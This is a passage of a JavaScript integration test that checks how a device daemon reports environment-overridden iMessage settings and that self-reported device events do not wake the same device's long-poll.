    const dev = await owner.post("/api/v1/devices", { id: "remote-c4", name: "Remote C4" });
    const daemon = new DeviceDaemon({
      configDir: devDir,
      deviceId: "remote-c4",
      hubUrl: rt.url,
      token: dev.token,
      // 模拟进程环境变量覆写 AH_IMESSAGE_WAKE
      env: { AH_IMESSAGE_WAKE: "0" },
      runner: async () => ({ code: 0, stdout: "{}", stderr: "" }),
    });
    await daemon.syncNow();

    const accepted = await owner.post("/api/v1/devices/remote-c4/settings", {
      imessage: { enabled: true, targets: ["+8613800138009"] },
    });
    await daemon.runOnce();
    const applied = rt.broker.getDeviceSettingsResult("remote-c4");
    assert.equal(applied?.request_id, accepted.request_id);
    assert.equal(applied?.ok, true);
    assert.equal(applied?.code, "env_overridden");
    assert.ok(String(applied?.message || "").includes("AH_IMESSAGE_WAKE"));
    assert.ok(Array.isArray(applied?.changed_keys) && applied.changed_keys.includes("AH_IMESSAGE_WAKE"));
    assert.equal(applied?.restart_required, false);

    // P2: device.settings_applied 与 device.doctor_reported 不应唤醒同设备长轮询
    const baseSeq = rt.broker.currentSeq();
    const ac = new AbortController();
    let wokeEarly = false;
    const waitP = rt.broker
      .waitForChange({ scope: "device", sinceSeq: baseSeq, timeoutSec: 5, deviceId: "remote-c4", signal: ac.signal })
      .then((r) => {
        if (r?.woke) wokeEarly = true;
        return r;
      });
    rt.broker.publish({ type: "device.settings_applied", seq: rt.store.nextSeq(), deviceId: "remote-c4" });
    rt.broker.publish({ type: "device.doctor_reported", seq: rt.store.nextSeq(), deviceId: "remote-c4" });
    await new Promise((r) => setTimeout(r, 30));
    ac.abort();
    await waitP;
    assert.equal(wokeEarly, false, "自上报事件不应触发设备长轮询假唤醒");
  } finally {
    await rt.stop();
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});
